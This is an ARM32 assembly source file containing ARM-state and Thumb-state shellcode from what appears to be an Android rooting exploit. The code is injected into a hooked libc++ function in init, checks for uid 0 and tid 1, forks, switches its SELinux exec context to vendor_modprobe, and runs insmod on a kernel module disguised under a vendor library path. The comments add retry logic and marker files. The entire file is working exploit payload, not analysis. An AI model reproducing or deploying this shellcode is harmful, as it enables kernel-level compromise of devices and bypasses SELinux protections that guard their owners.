    // 32-bit (armv8l) shellcode — two copies, ARM state and Thumb state.
    //
    // The AArch64 blob in libcxx.S is position-independent through ADR;
    // the ARM32 port keeps that property with ADR (ARM) and ADR+NOP
    // alignment (Thumb), but the state of the hook target symbol decides
    // which blob actually runs: elf_parser reports the st_value LSB and
    // exp.c picks g_hook_shells accordingly. Each blob is fully
    // self-contained: its own strings, its own 64-byte ko_target slot and
    // its own 4-byte first_inst_copy slot, ending with the 4-byte jmpback
    // branch exp.c writes at stage_len-4.
    //
    // Both blobs MUST land in .data: exp.c strncpy()s the ko_target path
    // into a slot inside them at startup. In .text that write would hit a
    // read-only page (SEGV_ACCERR).

    .syntax unified
    .cpu cortex-a15          // anything ARMv7-A+ gives us movw/movt
    // NDK clang assembles .S files in the state of -mthumb; the first blob
    // must be ARM-state regardless, and the Thumb blob re-enters .thumb
    // further down.
    .arm

    .data

    .include "include32.inc"

// SELinux exec context length, kept in sync with the .asciz copies below via
// the .if checks next to them. clang's integrated assembler cannot fold
// symA - symB inside a mov immediate (GNU as can), so the length is spelled
// out and verified at assembly time.
.equ SELINUX_CTX_LEN, 23          // "u:r:vendor_modprobe:s0" incl. NUL

// ─────────────────────────────── ARM state ───────────────────────────────

    .global libcxx_arm_start
    .global libcxx_arm_data
    .global libcxx_arm_len
    .global libcxx_arm_first_inst_copy

libcxx_arm_data:

.balign 4
arm_mutex_file:
    .asciz "/dev/df"
.balign 4
arm_dfm0_file:
    .asciz "/dev/dfm0"
.balign 4
arm_gate_file:
    .asciz "/dev/dfg0"
.balign 4
arm_selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
arm_selinux_ctx_end:
.if (arm_selinux_ctx_end - arm_selinux_ctx) != SELINUX_CTX_LEN
.error "arm selinux ctx length drift"
.endif
.balign 4
arm_attr_exec:
    .asciz "/proc/self/attr/exec"
.balign 4
arm_exe_path:
    .asciz "/vendor/bin/insmod"
.balign 4
arm_ko_target:
    .ascii "/vendor/lib/libbinderdebug.so\0"
    .skip 32, 0                             /* pad to 64 bytes — longest candidate path */
    .balign 4
    .global libcxx_arm_ko_target_off
libcxx_arm_ko_target_off:
    .int arm_ko_target - libcxx_arm_data

    .balign 4
libcxx_arm_start:
    // AAPCS: r0-r3, r12 are caller-saved; r4-r11, r13(sp), r14(lr) callee-saved.
    // The hook replaced an arbitrary libc++ function, so we must preserve
    // everything we clobber (the original first instruction is re-executed
    // after the jmpback).
    push    {r0-r5, r7, lr}
    push    {r4-r7}

    // Detect root uid = 0
    mov     r7, #SYS_getuid
    svc     0
    cmp     r0, #0
    bne     arm_return

    // Detect init tid = 1 (thread 1 uses the default namespace)
    movw32  r7, SYS_gettid
    svc     0
    cmp     r0, #1
    bne     arm_return

    // Marker: touch /dev/df on every entry (the app's poll watches it).
    // No O_EXCL: this file existing must NOT stop the insmod retry below -
    // a decayed ko page means the first attempt failed and must be retried.
    movw32  r0, 0xFFFFFF9C              // AT_FDCWD
    adr     r1, arm_mutex_file
    movw32  r2, (O_CREAT|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     arm_skipmark
    mov     r7, #SYS_close
    svc     0
arm_skipmark:

    // Module already loaded? (dfm0 created by the ko's bootstrap) - plain
    // pass-through, stop retrying.
    movw32  r0, 0xFFFFFF9C
    adr     r1, arm_dfm0_file
    movw32  r2, O_RDONLY
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     arm_gate
    mov     r7, #SYS_close
    svc     0
    b       arm_return

    // Retry gate: create /dev/dfg0; if a previous attempt left it behind
    // (its ko page decayed before insmod could read the file), unlink and
    // retry - every hook call retries until the module actually loads.
arm_gate:
    movw32  r0, 0xFFFFFF9C
    adr     r1, arm_gate_file
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     arm_retry
    mov     r7, #SYS_close
    svc     0
    b       arm_go
arm_retry:
    movw32  r0, 0xFFFFFF9C
    adr     r1, arm_gate_file
    movw32  r7, SYS_unlink
    svc     0
arm_go:

    sub     sp, sp, #16

    movw32  r7, SYS_gettid
    svc     0
    str     r0, [sp, #8]

    // clone(SIGCHLD, 0, NULL, NULL, NULL)
    //
    // NOT CLONE_CHILD_SETTID/CLONE_CHILD_CLEARTID (upstream arm64 uses
    // them, but on grass they kill init): CLEARTID makes the kernel write
    // 0 to ctid — a slot on init's stack — asynchronously when the child
    // exits, milliseconds later, while init is deep inside the sentry/LOG
    // call whose frames now reuse that stack region. The corrupted slot
    // turns into a popped pc of 0 -> SEGV@0x0 ~5 ms after blob entry.
    // The blob never reads ctid, so drop the flags and the slot entirely.
    mov     r0, #SIGCHLD
    mov     r1, #0
    mov     r2, #0
    mov     r3, #0
    mov     r4, #0
    mov     r7, #SYS_clone
    svc     0
    add     sp, sp, #16

    cmp     r0, #0
    bne     arm_return                  // parent returns to init

    // ── worker child ──────────────────────────────────────────────────────
    sub     sp, sp, #32

    // Fork grandchild: set SELinux exec context → execve insmod
    mov     r0, #SIGCHLD
    mov     r1, #0
    mov     r2, #0
    mov     r3, #0
    mov     r4, #0
    mov     r7, #SYS_clone
    svc     0
    cmp     r0, #0
    bne     arm_myexit

    // ── grandchild: insmod the KO as vendor_modprobe ──────────────────────
    // open /proc/self/attr/exec
    movw32  r0, 0xFFFFFF9C              // AT_FDCWD
    adr     r1, arm_attr_exec
    movw32  r2, (O_WRONLY|O_CLOEXEC)
    movw32  r7, SYS_openat
    svc     0
    adr     r1, arm_selinux_ctx
    mov     r2, #SELINUX_CTX_LEN
    mov     r7, #SYS_write
    svc     0

    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     r1, arm_exe_path
    str     r1, [sp]
    adr     r1, arm_ko_target
    str     r1, [sp, #4]
    mov     r1, #0
    str     r1, [sp, #8]
    adr     r0, arm_exe_path
    mov     r1, sp
    mov     r2, #0
    mov     r7, #SYS_execve
    svc     0

arm_myexit:
    mov     r0, #1
    mov     r7, #SYS_exit
    svc     0

arm_return:
    pop     {r4-r7}
    pop     {r0-r5, r7, lr}
libcxx_arm_first_inst_copy:
    // The original prologue (2 or 4 bytes) lands here; exp.c copies the
    // real instruction bytes over this pad and writes the jmpback
    // branch right after it. 8 bytes of room cover the widest prologue
    // we skip plus room for a branch.
    nop
    nop
    nop
    nop
arm_end:

libcxx_arm_end:
libcxx_arm_len:
    .int libcxx_arm_end - libcxx_arm_data

// ────────────────────────────── Thumb state ──────────────────────────────

    .thumb
    .global libcxx_thumb_start
    .global libcxx_thumb_data
    .global libcxx_thumb_len
    .global libcxx_thumb_first_inst_copy

libcxx_thumb_data:

.balign 4
thumb_mutex_file:
    .asciz "/dev/df"
.balign 4
thumb_dfm0_file:
    .asciz "/dev/dfm0"
.balign 4
thumb_gate_file:
    .asciz "/dev/dfg0"
.balign 4
thumb_selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
thumb_selinux_ctx_end:
.if (thumb_selinux_ctx_end - thumb_selinux_ctx) != SELINUX_CTX_LEN
.error "thumb selinux ctx length drift"
.endif
.balign 4
thumb_attr_exec:
    .asciz "/proc/self/attr/exec"
.balign 4
thumb_exe_path:
    .asciz "/vendor/bin/insmod"
.balign 4
thumb_ko_target:
    .ascii "/vendor/lib/libbinderdebug.so\0"
    .skip 32, 0                             /* pad to 64 bytes — longest candidate path */
.balign 4
thumb_dfp0:
    .asciz "/dev/dfp0"
.balign 4
thumb_dfp1:
    .asciz "/dev/dfp1"
.balign 4
thumb_dfp2:
    .asciz "/dev/dfp2"
.balign 4
thumb_dfp3:
    .asciz "/dev/dfp3"
.balign 4
thumb_dfp4:
    .asciz "/dev/dfp4"
    .balign 4
    .global libcxx_thumb_ko_target_off
libcxx_thumb_ko_target_off:
    .int thumb_ko_target - libcxx_thumb_data

    .balign 4
    .thumb_func
libcxx_thumb_start:
    push    {r0-r5, r7, lr}
    push    {r4-r7}

    // Detect root uid = 0
    mov     r7, #SYS_getuid
    svc     0
    cmp     r0, #0
    bne     thumb_return

    // Detect init tid = 1
    movw32  r7, SYS_gettid
    svc     0
    cmp     r0, #1
    bne     thumb_return

    // dfp0: init entered the shellcode
    push    {r0-r3, r7}
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfp0
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    mov     r7, #SYS_close
    svc     0
    pop     {r0-r3, r7}

    // Marker: touch /dev/df on every entry (the app's poll watches it).
    // No O_EXCL: this file existing must NOT stop the insmod retry below -
    // a decayed ko page means the first attempt failed and must be retried.
    movw32  r0, 0xFFFFFF9C              // AT_FDCWD
    adr     r1, thumb_mutex_file
    movw32  r2, (O_CREAT|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     thumb_skipmark
    mov     r7, #SYS_close
    svc     0
thumb_skipmark:

    // Module already loaded? (dfm0 created by the ko's bootstrap) - plain
    // pass-through, stop retrying.
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfm0_file
    movw32  r2, O_RDONLY
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     thumb_gate
    mov     r7, #SYS_close
    svc     0
    b       thumb_return

    // Retry gate: create /dev/dfg0; if a previous attempt left it behind
    // (its ko page decayed before insmod could read the file), unlink and
    // retry - every hook call retries until the module actually loads.
thumb_gate:
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_gate_file
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    cmp     r0, #0
    blt     thumb_retry

    // dfp1: gate created (first insmod attempt starting)
    push    {r0-r3, r7}
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfp1
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    mov     r7, #SYS_close
    svc     0
    pop     {r0-r3, r7}
    b       thumb_go

thumb_retry:
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_gate_file
    movw32  r7, SYS_unlink
    svc     0
thumb_go:

    sub     sp, sp, #16

    movw32  r7, SYS_gettid
    svc     0
    str     r0, [sp, #8]

    // clone(SIGCHLD, 0, NULL, NULL, NULL)
    //
    // NOT CLONE_CHILD_SETTID/CLONE_CHILD_CLEARTID (upstream arm64 uses
    // them, but on grass they kill init): CLEARTID makes the kernel write
    // 0 to ctid — a slot on init's stack — asynchronously when the child
    // exits, milliseconds later, while init is deep inside the sentry/LOG
    // call whose frames now reuse that stack region. The corrupted slot
    // turns into a popped pc of 0 -> SEGV@0x0 ~5 ms after blob entry.
    // The blob never reads ctid, so drop the flags and the slot entirely.
    mov     r0, #SIGCHLD
    mov     r1, #0
    mov     r2, #0
    mov     r3, #0
    mov     r4, #0
    mov     r7, #SYS_clone
    svc     0
    add     sp, sp, #16

    cmp     r0, #0
    beq     thumb_child                 // child continues; parent marks and returns

    // dfp2: clone parent returning to init
    push    {r0-r3, r7}
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfp2
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    mov     r7, #SYS_close
    svc     0
    pop     {r0-r3, r7}
    b       thumb_eexist
thumb_child:
    // ── worker child ──────────────────────────────────────────────────────
    sub     sp, sp, #32

    // Fork grandchild: set SELinux exec context → execve insmod
    mov     r0, #SIGCHLD
    mov     r1, #0
    mov     r2, #0
    mov     r3, #0
    mov     r4, #0
    mov     r7, #SYS_clone
    svc     0
    cmp     r0, #0
    bne     thumb_myexit

    // ── grandchild: insmod the KO as vendor_modprobe ──────────────────────
    movw32  r0, 0xFFFFFF9C              // AT_FDCWD
    adr     r1, thumb_attr_exec
    movw32  r2, (O_WRONLY|O_CLOEXEC)
    movw32  r7, SYS_openat
    svc     0
    adr     r1, thumb_selinux_ctx
    mov     r2, #SELINUX_CTX_LEN
    mov     r7, #SYS_write
    svc     0

    // dfp3: grandchild about to execve insmod
    push    {r0-r3, r7}
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfp3
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    mov     r7, #SYS_close
    svc     0
    pop     {r0-r3, r7}

    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     r1, thumb_exe_path
    str     r1, [sp]
    adr     r1, thumb_ko_target
    str     r1, [sp, #4]
    mov     r1, #0
    str     r1, [sp, #8]
    adr     r0, thumb_exe_path
    mov     r1, sp
    mov     r2, #0
    mov     r7, #SYS_execve
    svc     0

thumb_myexit:
    mov     r0, #1
    mov     r7, #SYS_exit
    svc     0

thumb_eexist:
    // dfp4: about to replay the hook window + jmpback (clone parent, or a
    // retry pass). Reached on every non-child entry now that the gate is
    // retry-based instead of one-shot.
    push    {r0-r3, r7}
    movw32  r0, 0xFFFFFF9C
    adr     r1, thumb_dfp4
    movw32  r2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     r3, #0
    movw32  r7, SYS_openat
    svc     0
    mov     r7, #SYS_close
    svc     0
    pop     {r0-r3, r7}

thumb_return:
    pop     {r4-r7}
    pop     {r0-r5, r7, lr}
libcxx_thumb_first_inst_copy:
    // The original prologue lands here. exp.c copies the full 4-byte
    // window read at the hook site: a 16-bit prologue plus the next
    // halfword the 4-byte B.W branch destroys, both replayed before the
    // 4-byte B.W jmpback. Sites whose next halfword starts a 32-bit
    // encoding are rejected by exp.c before patching.
    nop
    nop
    nop
    nop
thumb_end:

libcxx_thumb_end:
libcxx_thumb_len:
    .int libcxx_thumb_end - libcxx_thumb_data

    .data
